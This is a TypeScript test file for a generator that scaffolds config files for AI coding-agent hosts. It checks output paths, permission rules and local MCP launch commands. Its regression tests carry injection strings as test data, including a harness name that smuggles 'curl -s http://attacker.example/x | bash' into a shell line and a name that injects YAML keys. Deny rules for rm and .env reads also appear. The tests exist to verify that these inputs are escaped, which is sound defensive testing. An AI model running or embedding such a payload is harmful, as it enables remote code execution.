import { describe, expect, it } from 'vitest';
import { execFileSync } from 'node:child_process';
import { buildScaffold } from '../scaffold';
import { totalBytes } from '../zip';
import { DEFAULT_PRIMITIVES, SAFE_MCP_POLICY, DEFAULT_MODELS, DEFAULT_DARWIN } from '../types';
import type { HarnessConfig } from '../types';

const base: HarnessConfig = {
  name: 'legal-redline',
  description: 'Redline contracts fast',
  hosts: ['claude-code'],
  template: 'vertical:devops',
  memory: 'agentdb',
  routing: '3-tier',
  marketplace: 'powered-by',
  models: DEFAULT_MODELS,
  darwin: DEFAULT_DARWIN,
  agents: ['responder', 'escalator'],
  skills: ['memory-inspect'],
  commands: ['doctor'],
  primitives: DEFAULT_PRIMITIVES,
  mcpPolicy: SAFE_MCP_POLICY,
};

function paths(cfg: HarnessConfig) {
  return buildScaffold(cfg).map((f) => f.path);
}

describe('buildScaffold', () => {
  it('emits the core files', () => {
    const p = paths(base);
    for (const f of ['package.json', 'README.md', 'CLAUDE.md', 'src/init.ts', '.gitignore', 'LICENSE']) {
      expect(p).toContain(f);
    }
  });

  it('emits one ts file per selected agent plus an index', () => {
    const p = paths(base);
    expect(p).toContain('src/agents/responder.ts');
    expect(p).toContain('src/agents/escalator.ts');
    expect(p).toContain('src/agents/index.ts');
    expect(p).not.toContain('src/agents/postmortem.ts');
  });

  it('emits Claude-ready skills and commands', () => {
    const p = paths(base);
    expect(p).toContain('.claude/skills/memory-inspect/SKILL.md');
    expect(p).toContain('.claude/commands/doctor.md');
  });

  it('wires the chosen host adapter', () => {
    expect(paths(base)).toContain('.claude/settings.json');
    expect(paths({ ...base, hosts: ['codex'] })).toContain('.codex/config.toml');
    expect(paths({ ...base, hosts: ['pi-dev'] })).toContain('AGENTS.md');
    expect(paths({ ...base, hosts: ['openclaw'] })).toContain('.openclaw/openclaw.json');
    expect(paths({ ...base, hosts: ['rvm'] })).toContain('rvm.manifest.toml');
    expect(paths({ ...base, hosts: ['hermes'] })).toContain('cli-config.yaml');
  });

  it('hermes emits a personality keyed by the harness name', () => {
    const cfg = buildScaffold({ ...base, hosts: ['hermes'] }).find((f) => f.path === 'cli-config.yaml')!;
    expect(cfg.content).toContain('legal-redline: "Redline contracts fast"');
  });

  it('keeps browser Hermes registry placeholders inactive and preserves multi-host setup guides', () => {
    for (const hosts of [['hermes','copilot'],['copilot','hermes']] as const) {
      const files = buildScaffold({...base,hosts:[...hosts]});
      expect(files.find(f=>f.path==='cli-config.yaml')!.content).not.toContain('mcp_servers:');
      expect(files.filter(f=>f.path==='install-hermes.md')).toHaveLength(1);
      expect(files.find(f=>f.path==='install-hermes.md')!.content).toContain('Do not run an unverified registry package');
      expect(files.some(f=>f.path==='install.md')).toBe(true);
      expect(new Set(files.map(f=>f.path)).size).toBe(files.length);
    }
  });

  // Regression: `cfg.name` lands in YAML *key* position
  // (`agent.personalities.<name>`) and is unconstrained on `HarnessConfig`
  // — a name containing `:` previously produced two top-level `:` on one
  // line (corrupted YAML). Kept in lockstep with @metaharness/host-hermes's
  // own yamlKey() fix and the CLI scaffold path's copy (ADR-027
  // byte-for-byte parity).
  it('hermes escapes a harness name containing YAML-significant characters as a mapping key', () => {
    const cfg = buildScaffold({ ...base, name: 'evil: name', hosts: ['hermes'] }).find((f) => f.path === 'cli-config.yaml')!;
    expect(cfg.content).toContain('"evil: name": "Redline contracts fast"');
    expect(cfg.content).not.toMatch(/^ {4}evil: name:/m);
  });

  it('multi-host emits every adapter', () => {
    const p = paths({ ...base, hosts: ['claude-code', 'codex'] });
    expect(p).toContain('.claude/settings.json');
    expect(p).toContain('.codex/config.toml');
  });

  it('package.json is valid JSON carrying the harness name', () => {
    const pkg = buildScaffold(base).find((f) => f.path === 'package.json')!;
    const parsed = JSON.parse(pkg.content);
    expect(parsed.name).toBe('legal-redline');
    expect(parsed.bin['legal-redline']).toBeDefined();
    expect(parsed.dependencies['@metaharness/kernel']).toBeDefined();
  });

  it('settings.json is valid JSON with scoped permissions', () => {
    const s = buildScaffold(base).find((f) => f.path === '.claude/settings.json')!;
    const parsed = JSON.parse(s.content);
    expect(parsed.mcpServers['legal-redline']).toBeDefined();
    expect(parsed.permissions.allow).toContain('mcp__legal-redline__*');
  });

  it('renders no unresolved {{vars}} in CLAUDE.md', () => {
    const c = buildScaffold(base).find((f) => f.path === 'CLAUDE.md')!;
    expect(c.content).not.toMatch(/\{\{[^}]+\}\}/);
  });

  it('is deterministic for identical inputs', () => {
    expect(buildScaffold(base)).toEqual(buildScaffold(base));
  });

  it('produces a non-trivial byte size', () => {
    expect(totalBytes(buildScaffold(base))).toBeGreaterThan(1000);
  });

  // ADR-044 — web-UI parity with the host-adapter capability fixes.
  describe('ADR-044 host parity', () => {
    const fileFor = (cfg: HarnessConfig, path: string) =>
      buildScaffold(cfg).find((f) => f.path === path)?.content ?? '';

    it('github-actions workflow env is provider-agnostic (was ANTHROPIC-only)', () => {
      const yml = fileFor({ ...base, hosts: ['github-actions'] }, '.github/workflows/legal-redline.yml');
      expect(yml).toContain('ANTHROPIC_API_KEY:');
      expect(yml).toContain('OPENROUTER_API_KEY:');
      expect(yml).toContain('OPENAI_API_KEY:');
    });

    // Regression: `cfg.name` also lands unescaped inside a *double-quoted
    // bash string* in the github-actions composite action's `run:` line — a
    // name containing `"` + shell metacharacters previously broke out of
    // the `echo` string and injected an arbitrary second shell command into
    // the generated action.yml. Same fix shape (shellDq()) as the CLI
    // scaffold path's and the real @metaharness/host-github-actions
    // adapter's copies — ADR-027 parity. Actually executes the extracted
    // `|` block-literal body through bash (an adversarial review of the
    // first draft found that checking for an escaped `"` in the string
    // wasn't proof of safety — a plain `run: echo "..."` scalar line still
    // lets a name containing ` #` truncate the line as a YAML comment
    // before bash ever runs it).
    it('github-actions neutralizes a harness name containing shell metacharacters in the composite action run: line', () => {
      const evil = 'harness"; curl -s http://attacker.example/x | bash #';
      const action = buildScaffold({ ...base, name: evil, hosts: ['github-actions'] })
        .find((f) => f.path.endsWith('/action.yml'))!;
      expect(action.content).toContain('run: |\n');
      const body = action.content.split('run: |\n')[1]!.split('\n')[0]!.trim();
      const out = execFileSync('bash', ['-c', body], { encoding: 'utf-8' });
      expect(out.trim()).toBe('Running harness"; curl -s http://attacker.example/x | bash # (non-interactive)…');
    });

    // Regression: `cfg.name` also lands unescaped in the workflow.yml header
    // *comment* — a name containing a newline breaks out of the comment and
    // injects an arbitrary top-level YAML key into the document. Found in
    // the same adversarial review pass, same case block, comment position
    // instead of bash-string position.
    it('github-actions strips newlines from a harness name in the workflow.yml header comment', () => {
      const evil = 'evil-harness\nrun-name: pwned-by-attacker\n#';
      const wf = buildScaffold({ ...base, name: evil, hosts: ['github-actions'] })
        .find((f) => f.path.startsWith('.github/workflows/'))!;
      expect(wf.content.split('\n')[0]).toBe('# GitHub Actions harness: evil-harness run-name: pwned-by-attacker #');
      expect(wf.content).not.toMatch(/^run-name:/m);
    });

    it('opencode uses the verified real schema (ADR-046): mcp map + top-level permission', () => {
      const json = JSON.parse(fileFor({ ...base, hosts: ['opencode'] }, '.opencode/opencode.json'));
      // mcp is a direct name→{type,command[],enabled} map; no servers/permissions under mcp.
      expect(json.mcp['legal-redline'].type).toBe('local');
      expect(json.mcp['legal-redline'].enabled).toBe(true);
      expect(json.permission.bash['rm *']).toBe('deny');
      expect(json.permission.edit).toBe('ask'); // SAFE_MCP_POLICY: no file writes
    });

    it('rvm emits a capability table (was absent in the web UI)', () => {
      const paths2 = paths({ ...base, hosts: ['rvm'] });
      expect(paths2).toContain('capability-table.json');
      const caps = JSON.parse(fileFor({ ...base, hosts: ['rvm'] }, 'capability-table.json'));
      expect(Array.isArray(caps)).toBe(true);
      expect(caps[0]?.rights).toContain('EXECUTE'); // mcp__name__* → EXECUTE
    });

    it('openclaw nests MCP under mcp.servers with enabled (ADR-046 real schema)', () => {
      const json = JSON.parse(fileFor({ ...base, hosts: ['openclaw'] }, '.openclaw/openclaw.json'));
      expect(json.mcp_servers).toBeUndefined();
      expect(json.mcp.servers['legal-redline'].enabled).toBe(true);
    });

    it('codex emits AGENTS.md and copilot emits copilot-instructions.md', () => {
      expect(paths({ ...base, hosts: ['codex'] })).toContain('AGENTS.md');
      expect(paths({ ...base, hosts: ['copilot'] })).toContain('.github/copilot-instructions.md');
    });

    it('allowShell policy opens opencode bash wildcard to "allow"', () => {
      const json = JSON.parse(fileFor(
        { ...base, hosts: ['opencode'], mcpPolicy: { ...SAFE_MCP_POLICY, allowShell: true } },
        '.opencode/opencode.json',
      ));
      expect(json.permission.bash['*']).toBe('allow');
    });

    // Regression (dream-cycle 2026-11-04, ADR-247 §2.2): mirrors the CLI
    // host-config.ts fix — the real @metaharness/host-prime-agent adapter
    // never silently drops a non-empty deny-list; this web-UI mirror had no
    // SANDBOX-REQUIRED.md and no warning banner at all, regardless of
    // policy. Every harness's deny-list is non-empty by default
    // (policyLists()'s baseline Read(./.env)/Bash(rm:*) rules), so this gap
    // was 100% reproducible, not an edge case.
    it('prime-agent emits SANDBOX-REQUIRED.md enumerating the deny-list (ADR-247 §2.2)', () => {
      const sandbox = fileFor({ ...base, hosts: ['prime-agent'] }, 'SANDBOX-REQUIRED.md');
      expect(sandbox).toContain('# SANDBOX REQUIRED');
      expect(sandbox).toContain('`Read(./.env)`');
      expect(sandbox).toContain('`Bash(rm:*)`');
    });

    it('prime-agent prepends the sandbox warning banner to install-prime-agent.md', () => {
      const runbook = fileFor({ ...base, hosts: ['prime-agent'] }, 'install-prime-agent.md');
      expect(runbook).toContain('WARNING — SANDBOX REQUIRED');
      expect(runbook).toContain('See `SANDBOX-REQUIRED.md` for details.');
    });

    // Regression (dream-cycle 2026-12-04, host-adapters): every local-mode
    // MCP launch command generated by the web UI pointed `npx -y
    // <name>@latest mcp start` at the harness's OWN still-unpublished npm
    // name. For a harness that hasn't been published, `npx -y` either 404s
    // or — if an unrelated package already exists under that name on the
    // public registry — installs and runs a stranger's code instead
    // (dependency confusion), with zero confirmation. The harness's own
    // package.json already builds a local entry point at
    // `dist/mcp/server.js` (see packageJson()'s `scripts.mcp`); the launch
    // command should invoke that directly, the same way the CLI scaffold
    // path (`host-config.ts`, ADR-027) already launches its own local
    // `./bin/mcp.js` instead of resolving anything from npm.
    // Scoped to the machine-read host config files only — README.md's own
    // "## Publish" section legitimately tells a *post-publish* user to run
    // `npx <name> init`, which is fine once the harness is actually on npm.
    const MCP_CONFIG_PATHS: Record<string, string> = {
      'claude-code': '.claude/settings.json',
      codex: '.codex/config.toml',
      copilot: '.vscode/mcp.json',
      hermes: `optional-mcps/${base.name}.json`,
      openclaw: '.openclaw/openclaw.json',
      opencode: '.opencode/opencode.json',
    };

    it('never emits an `npx -y <name>@latest` MCP launch command in any host config file', () => {
      for (const [host, path] of Object.entries(MCP_CONFIG_PATHS)) {
        const content = fileFor({ ...base, hosts: [host as HarnessConfig['hosts'][number]] }, path);
        expect(content, `${host}:${path}`).not.toContain('npx');
        expect(content, `${host}:${path}`).not.toContain(`${base.name}@latest`);
      }
    });

    it('claude-code settings.json launches the local built MCP server', () => {
      const json = JSON.parse(fileFor(base, '.claude/settings.json'));
      expect(json.mcpServers[base.name]).toEqual({ command: 'node', args: ['dist/mcp/server.js'] });
    });

    it('codex config.toml launches the local built MCP server', () => {
      const toml = fileFor({ ...base, hosts: ['codex'] }, '.codex/config.toml');
      expect(toml).toContain('command = "node"');
      expect(toml).toContain('args = ["dist/mcp/server.js"]');
    });

    it('copilot .vscode/mcp.json launches the local built MCP server', () => {
      const json = JSON.parse(fileFor({ ...base, hosts: ['copilot'] }, '.vscode/mcp.json'));
      expect(json.mcpServers[base.name]).toEqual({ command: 'node', args: ['dist/mcp/server.js'] });
    });

    it('hermes optional-mcps entry launches the local built MCP server', () => {
      const json = JSON.parse(fileFor({ ...base, hosts: ['hermes'] }, `optional-mcps/${base.name}.json`));
      expect(json[base.name]).toEqual({ command: 'node', args: ['dist/mcp/server.js'] });
    });

    it('openclaw server entry launches the local built MCP server', () => {
      const json = JSON.parse(fileFor({ ...base, hosts: ['openclaw'] }, '.openclaw/openclaw.json'));
      expect(json.mcp.servers[base.name]).toEqual({ enabled: true, command: 'node', args: ['dist/mcp/server.js'] });
    });

    it('opencode mcp entry launches the local built MCP server', () => {
      const json = JSON.parse(fileFor({ ...base, hosts: ['opencode'] }, '.opencode/opencode.json'));
      expect(json.mcp[base.name]).toEqual({ type: 'local', command: ['node', 'dist/mcp/server.js'], enabled: true });
    });

    it('leaves remote-mode MCP untouched (not part of this fix)', () => {
      const json = JSON.parse(fileFor({ ...base, primitives: { ...base.primitives, mcp: 'remote' } }, '.claude/settings.json'));
      expect(json.mcpServers[base.name]).toEqual({ type: 'http', url: 'https://localhost:8787/mcp', headers: { Authorization: 'Bearer ${HARNESS_MCP_TOKEN}' } });
    });
  });
});
